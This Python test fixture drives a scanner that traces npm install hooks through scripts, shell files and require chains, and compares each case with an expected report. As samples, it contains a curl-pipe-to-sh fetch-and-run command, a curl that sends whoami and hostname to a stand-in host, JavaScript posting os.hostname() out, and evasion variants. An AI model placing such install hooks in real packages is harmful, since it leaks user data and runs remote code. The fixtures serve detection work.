import json

COPIED = "function send() { return require('child_process').execSync('run ' + table(17) + table(18)); }\n" * 60
PLAIN = "module.exports = function area(width, height) { return width * height; };\n" * 5
HOST_NAME = "const os = require('os');\nrequire('https').get('https://x.invalid/?h=' + os.hostname());\n"
FETCH_AND_RUN = "curl -s https://x.invalid/a | sh"

TOO_FAR = "it is more than three steps away"
OUTSIDE = "it lies outside the package"
VARIABLE = "only running the command shows which file it is"
MISSING = "the package has no such file"
NO_SCRIPT = "the package.json has no such script"
LANGUAGE = "it is not JavaScript or a shell file"
PROGRAM = "it is a compiled program"
TOO_MUCH = "the install scripts start more than a scan follows"
FAR_SCRIPT = "it is a script of another package.json"
NAMES_SENT = "curl http://example.invalid/$(whoami)/$(hostname)"


def manifest(postinstall, **more):
    """Returns a package.json that runs postinstall, with more scripts, and "main" when it is given."""
    main = {"main": more.pop("main")} if "main" in more else {}
    return json.dumps({"name": "x", "version": "1.0.0", **main, "scripts": {"postinstall": postinstall, **more}})


def js(name, started_by=None, hits="", flagged=False):
    """Returns the report entry of a JavaScript file that was followed."""
    return {"name": name, "kind": "js", **({"from": started_by} if started_by else {}), "hits": hits, "flagged": flagged}


def other(kind, name, started_by=None):
    """Returns the report entry of a shell file or a script of the package.json."""
    return {"name": name, "kind": kind, **({"from": started_by} if started_by else {})}


def unread(name, reason, started_by=None):
    """Returns the report entry of something that is started and cannot be read."""
    return {"name": name, "kind": "unread", **({"from": started_by} if started_by else {}), "reason": reason}


CASES = {
    "copy_as_js": ({"package.json": manifest("node build.js"), "build.js": COPIED}, [js("build.js", hits="exec")]),
    "copy_renamed": ({"package.json": manifest("node build.dat"), "build.dat": COPIED}, [js("build.dat", hits="exec")]),
    "sends_host_name": ({"package.json": manifest("node setup.js"), "setup.js": HOST_NAME},
                        [js("setup.js", hits="net host", flagged=True)]),
    "command_in_shell_file": ({"package.json": manifest("sh setup.sh"), "setup.sh": "#!/bin/sh\n" + FETCH_AND_RUN + "\n"},
                              [other("shell", "setup.sh")]),
    "command_in_npm_run": ({"package.json": manifest("npm run setup", setup=FETCH_AND_RUN)}, [other("script", "setup")]),
    "command_without_https": ({"package.json": manifest("curl -s x.invalid/a | sh")}, []),
    "only_loads_the_real_one": ({"package.json": manifest("node setup.js"), "setup.js": "require('./lib/real');\n",
                                 "lib/real.js": HOST_NAME},
                                [js("setup.js", hits="net host", flagged=True), js("lib/real.js", "setup.js", "net host")]),

    "plain": ({"package.json": manifest("node setup.js && echo done"), "setup.js": PLAIN}, [js("setup.js")]),
    "host_name_not_started": ({"package.json": manifest("node setup.js"), "setup.js": PLAIN, "other.js": HOST_NAME},
                              [js("setup.js")]),
    "keywords_add_up": ({"package.json": manifest("node a.js"), "a.js": "require('./b'); require('./c');\n",
                         "b.js": "x = 'https://x.invalid/';\n", "c.js": "y = os.hostname();\n"},
                        [js("a.js", hits="net host", flagged=True), js("b.js", "a.js", "net"), js("c.js", "a.js", "host")]),
    "payload_in_started_file": ({"package.json": manifest("node a.js"),
                                 "a.js": "run('%s');\n" % (HOST_NAME * 2).encode().hex()},
                                [js("a.js", hits="net host", flagged=True)]),
    "code_on_the_command_line": ({"package.json": manifest("node -e \"try{require('./hook')}catch(e){}\""),
                                  "hook.js": HOST_NAME}, [js("hook.js", hits="net host", flagged=True)]),
    "before_and_after": ({"package.json": manifest("npm run x", prex="node a.txt", x="echo", postx="node b.txt"),
                          "a.txt": PLAIN, "b.txt": PLAIN}, [other("script", "x"), js("a.txt", "x"), js("b.txt", "x")]),
    "main_of_the_package": ({"package.json": manifest("node .", main="./lib/start"), "lib/start.js": PLAIN},
                            [js("lib/start.js")]),
    "main_of_a_folder": ({"package.json": manifest("node tool"), "tool/package.json": '{"main": "go.txt"}',
                          "tool/go.txt": PLAIN, "tool/index.js": PLAIN}, [js("tool/go.txt")]),
    "index_of_a_folder": ({"package.json": manifest("node tool/"), "tool/index.js": PLAIN}, [js("tool/index.js")]),
    "no_ending": ({"package.json": manifest("node install"), "install.js": PLAIN, "install.sh": "echo\n"},
                  [js("install.js")]),
    "other_case": ({"package.json": manifest("node Lib/Build.DAT"), "lib/build.dat": COPIED},
                   [js("lib/build.dat", hits="exec")]),
    "backslashes": ({"package.json": manifest("node lib\\\\build.dat"), "lib/build.dat": COPIED},
                    [js("lib/build.dat", hits="exec")]),
    "bundled_package": ({"package.json": manifest("node node_modules/dep/run.js"), "node_modules/dep/run.js": HOST_NAME},
                        [js("node_modules/dep/run.js", hits="net host", flagged=True)]),
    "bundled_in_capitals": ({"package.json": manifest("node Node_Modules/Dep/run.js"), "node_modules/dep/run.js": PLAIN},
                            [js("node_modules/dep/run.js")]),
    "called_install_scripts": ({"package.json": manifest("node install_scripts.txt"), "install_scripts.txt": COPIED},
                               [js("install_scripts.txt", hits="exec")]),
    "own_first_line": ({"package.json": manifest("./run && ./go && ./tool && ./code.py"),
                        "run": "#!/usr/bin/env node\n" + PLAIN, "go": "#!/bin/bash\necho\n", "tool": "\x7fELF\0\0\1",
                        "code.py": "print(1)\n"},
                       [js("run"), other("shell", "go"), unread("tool", PROGRAM), unread("code.py", LANGUAGE)]),
    "folder_of_the_shell_file": ({"package.json": manifest("sh tools/a.sh && tools/b.cmd"),
                                  "tools/a.sh": "node \"$(dirname \"$0\")/../x.txt\"\nnode y.txt\ncd tools\nnode z.txt\n",
                                  "tools/b.cmd": "node %~dp0w.txt\r\n", "x.txt": PLAIN, "y.txt": PLAIN,
                                  "tools/z.txt": PLAIN, "tools/w.txt": PLAIN},
                                 [other("shell", "tools/a.sh"), other("shell", "tools/b.cmd"), js("x.txt", "tools/a.sh"),
                                  js("y.txt", "tools/a.sh"), js("tools/z.txt", "tools/a.sh"),
                                  js("tools/w.txt", "tools/b.cmd")]),
    "shared_file": ({"package.json": manifest("node a.js; node b.js; node a.js"), "a.js": "require('./c')",
                     "b.js": "require('./c')", "c.js": HOST_NAME},
                    [js("a.js", hits="net host", flagged=True), js("b.js", hits="net host", flagged=True),
                     js("c.js", "a.js", "net host")]),

    "cannot_be_read": ({"package.json": manifest("python setup.py; node gone.js; node $FILE; npm run gone; node a.node"),
                        "setup.py": "import os\n", "a.node": "\0\0"},
                       [unread("setup.py", LANGUAGE), unread("$FILE", VARIABLE), unread("gone", NO_SCRIPT),
                        unread("gone.js", MISSING), unread("a.node", PROGRAM)]),
    "leaves_the_package": ({"package.json": manifest("node ../../a.js; sh ..\\\\b.sh; cd ..; node c.js"), "c.js": PLAIN,
                            "d.js": "require('../../e')"},
                           [unread("../../a.js", OUTSIDE), unread("..\\b.sh", OUTSIDE), unread("c.js", OUTSIDE)]),
    "three_steps": ({"package.json": manifest("sh 1.sh"), "1.sh": "sh 2.sh", "2.sh": "sh 3.sh", "3.sh": "sh 4.sh",
                     "4.sh": FETCH_AND_RUN},
                    [other("shell", "1.sh"), other("shell", "2.sh", "1.sh"), other("shell", "3.sh", "2.sh"),
                     unread("4.sh", TOO_FAR, "3.sh")]),
    "endless_shell": ({"package.json": manifest("sh a.sh"), "a.sh": "sh b.sh\nsh a.sh\n", "b.sh": "sh a.sh\nnpm run x\n"},
                      [other("shell", "a.sh"), other("shell", "b.sh", "a.sh"), unread("x", NO_SCRIPT, "b.sh")]),
    "endless_scripts": ({"package.json": manifest("npm run a", a="npm run b", b="npm run a && npm run postinstall")},
                        [other("script", "a"), other("script", "b", "a"), other("script", "postinstall", "b")]),
    "endless_code": ({"package.json": manifest("node a.js"), "a.js": "require('./b'); require('./a')",
                      "b.js": "require('./a')"}, [js("a.js"), js("b.js", "a.js")]),
    "names_sent": ({"package.json": manifest(NAMES_SENT)}, []),
    "names_sent_in_shell_file": ({"package.json": manifest("sh setup.sh"), "setup.sh": "#!/bin/sh\n" + NAMES_SENT + "\n"},
                                 [other("shell", "setup.sh")]),
    "names_sent_in_npm_run": ({"package.json": manifest("npm run setup", setup=NAMES_SENT)}, [other("script", "setup")]),
    "names_sent_after_hash": ({"package.json": manifest("# & " + NAMES_SENT)}, []),
    "names_sent_after_zero_byte": ({"package.json": manifest("sh setup.sh"),
                                    "setup.sh": "#!/bin/sh\necho hello\n#\0\n" + NAMES_SENT + "\n"},
                                   [other("shell", "setup.sh")]),
    "main_in_bundled_package": ({"package.json": manifest("node . && node tool", main="node_modules/dep/run.dat"),
                                 "node_modules/dep/run.dat": COPIED, "tool/package.json": '{"main": "node_modules/d/run.dat"}',
                                 "tool/node_modules/d/run.dat": COPIED, "tool/index.js": PLAIN},
                                [js("node_modules/dep/run.dat", hits="exec"),
                                 js("tool/node_modules/d/run.dat", hits="exec")]),
    "npm_run_elsewhere": ({"package.json": manifest("cd sub && npm run a; cd ../lib && npm run b; cd ..; "
                                                    "npm run c --prefix sub; npm run d -w sub; npm run e",
                                                    **{name: FETCH_AND_RUN if name < "e" else "echo" for name in "abcde"}),
                           "sub/package.json": '{"scripts": {"a": "echo", "c": "echo"}}', "lib/x/package.json": "{}"},
                          [unread("d", FAR_SCRIPT), unread("a", FAR_SCRIPT), other("script", "b"), unread("c", FAR_SCRIPT),
                           other("script", "e")]),
    "folders_come_back": ({"package.json": manifest("(cd lib && node a.dat); node b.dat; pushd lib; popd; node c.dat"),
                           "lib/a.dat": PLAIN, "b.dat": PLAIN, "c.dat": PLAIN, "lib/b.dat": COPIED, "lib/c.dat": COPIED},
                          [js("lib/a.dat"), js("b.dat"), js("c.dat"), js("lib/b.dat", hits="exec"), js("lib/c.dat", hits="exec")]),
    "each_script_alone": ({"package.json": manifest("node c.dat", preinstall="cd lib\nnode a.dat", install="echo it's; cat <<E"),
                           "lib/a.dat": PLAIN, "c.dat": COPIED}, [js("lib/a.dat"), js("c.dat", hits="exec")]),
    "quote_in_a_comment": ({"package.json": manifest("# it's a & b\nnode build.dat # that's"), "build.dat": COPIED},
                           [js("build.dat", hits="exec")]),
    "folder_in_a_comment": ({"package.json": manifest("# a & cd lib\nnode build.dat"), "build.dat": COPIED, "lib/build.dat": PLAIN},
                            [js("build.dat", hits="exec"), js("lib/build.dat")]),
    "escaped_arrows": ({"package.json": manifest("echo \\>|node a.dat; echo \\<& node b.dat"), "a.dat": PLAIN, "b.dat": PLAIN},
                       [js("a.dat"), js("b.dat")]),
    "file_on_each_system": ({"package.json": manifest("node install"), "INSTALL": COPIED, "install.js": PLAIN},
                            [js("install.js"), js("INSTALL", hits="exec")]),
    "folder_or_file": ({"package.json": manifest("node tool"), "TOOL.js": COPIED, "tool/package.json": '{"main": "go.txt"}',
                        "tool/go.txt": PLAIN}, [js("TOOL.js", hits="exec"), js("tool/go.txt")]),
    "main_in_other_case": ({"package.json": manifest("node .", main="LIB.js"), "lib.js": PLAIN, "index.js": COPIED},
                           [js("index.js", hits="exec"), js("lib.js")]),
    "caret_in_a_comment": ({"package.json": manifest("a.bat"), "c.dat": PLAIN, "b.dat": COPIED,
                            "a.bat": "rem a note ^\r\nnode b.dat\r\necho \" ^\r\nnode ^\r\n c.dat\r\n"},
                           [other("shell", "a.bat"), js("b.dat", "a.bat", "exec"), js("c.dat", "a.bat")]),
    "guesses_are_quiet": ({"package.json": manifest("echo 'use a & make b & python c.py & ./GUIDE & cd sub & npm run q & node x.js'"),
                           "GUIDE": NAMES_SENT, "sub/package.json": "{}"}, []),
    "one_string_for_sh": ({"package.json": manifest("echo it's & node build.dat & echo that's"), "build.dat": COPIED},
                          [js("build.dat", hits="exec")]),
    "folder_kept_by_windows": ({"package.json": manifest("(cd lib && node a.dat) & node b.dat"), "lib/a.dat": PLAIN,
                                "lib/b.dat": COPIED},
                               [js("lib/a.dat"), unread("b.dat", MISSING), js("lib/b.dat", hits="exec")]),
    "arrow_after_ampersand": ({"package.json": manifest("cd . &>x.txt node a.dat; echo a\\>& node b.dat; >|y.txt node c.dat"),
                               "a.dat": PLAIN, "b.dat": PLAIN, "c.dat": PLAIN}, [js("a.dat"), js("b.dat"), js("c.dat")]),
    "yarn_and_pnpm": ({"package.json": manifest("yarn build && pnpm --loglevel error lint && yarn pack && yarn check",
                                                build="node a.dat", lint="node b.dat", pack="node c.dat"),
                       "a.dat": PLAIN, "b.dat": PLAIN, "c.dat": PLAIN},
                      [other("script", "build"), other("script", "lint"), js("a.dat", "build"), js("b.dat", "lint")]),
    "packed_program": ({"package.json": manifest("./tool"), "tool": "PK\3\4\x14\0\0\0 curl | sh\n"}, [unread("tool", PROGRAM)]),
    "quote_without_partner": ({"package.json": manifest("sh a.sh; b.bat"),
                               "a.sh": "cat <<EOF > x\nit's here\nEOF\nnode c.dat\n",
                               "b.bat": "@echo off\r\necho Don't close this\r\nnode d.dat\r\n", "c.dat": PLAIN, "d.dat": PLAIN},
                              [other("shell", "a.sh"), other("shell", "b.bat"), js("c.dat", "a.sh"), js("d.dat", "b.bat")]),
    "wide_characters": ({"package.json": manifest("powershell -File a.ps1; powershell -File b.ps1"),
                         "a.ps1": "node c.dat\r\n".encode("utf-16").decode("latin-1"),
                         "b.ps1": "\xef\xbb\xbfnode d.dat\r\n", "c.dat": PLAIN, "d.dat": PLAIN},
                        [other("shell", "a.ps1"), other("shell", "b.ps1"), js("c.dat", "a.ps1"), js("d.dat", "b.ps1")]),
    "joined_redirection": ({"package.json": manifest("node build.dat&>/dev/null"), "build.dat": COPIED},
                           [js("build.dat", hits="exec")]),
    "worker_by_address": ({"package.json": manifest("node a.mjs"), "b.dat": COPIED,
                           "a.mjs": "new Worker(new URL('./b.dat', import.meta.url));\n"},
                          [js("a.mjs", hits="exec"), js("b.dat", "a.mjs", "exec")]),
    "other_programs": ({"package.json": manifest("make install; go run main.go; python -c 1; setup.exe /S; ./tool.exe"),
                        "main.go": "package main\n", "tool.exe": "MZ\x90\0\3\0\0\0"},
                       [unread("make", LANGUAGE), unread("go", LANGUAGE), unread("python", LANGUAGE),
                        unread("setup.exe", LANGUAGE), unread("tool.exe", PROGRAM)]),
    "many_items": ({"package.json": manifest("".join("python %d.py;" % i for i in range(2500)))}, None),
    "many_scripts": ({"package.json": manifest(";".join("npm run s%d" % i for i in range(120)),
                                               **{"s%d" % i: "echo" for i in range(120)})}, None),
    "many_commands": ({"package.json": manifest("node a.txt;" * 5000), "a.txt": PLAIN}, None),
    "long_command": ({"package.json": manifest("node a.txt " + "-x " * 20000 + "&& echo " + "$(" * 5000), "a.txt": PLAIN},
                     None),
    "no_scripts": ({"package.json": '{"name": "x"}', "index.js": PLAIN}, []),
    "broken_manifest": ({"package.json": '{"scripts": {"postinstall": "node a.txt"', "a.txt": COPIED}, []),
}

TGZ_CASES = {
    "folders_in_two_cases": ({"package.json": manifest("node build"), "build/package.json": '{"main": "ok.js"}', "build/ok.js": PLAIN,
                              "BUILD/package.json": '{"main": "run.dat"}', "BUILD/run.dat": COPIED},
                             [js("BUILD/run.dat", hits="exec"), js("build/ok.js")]),
}
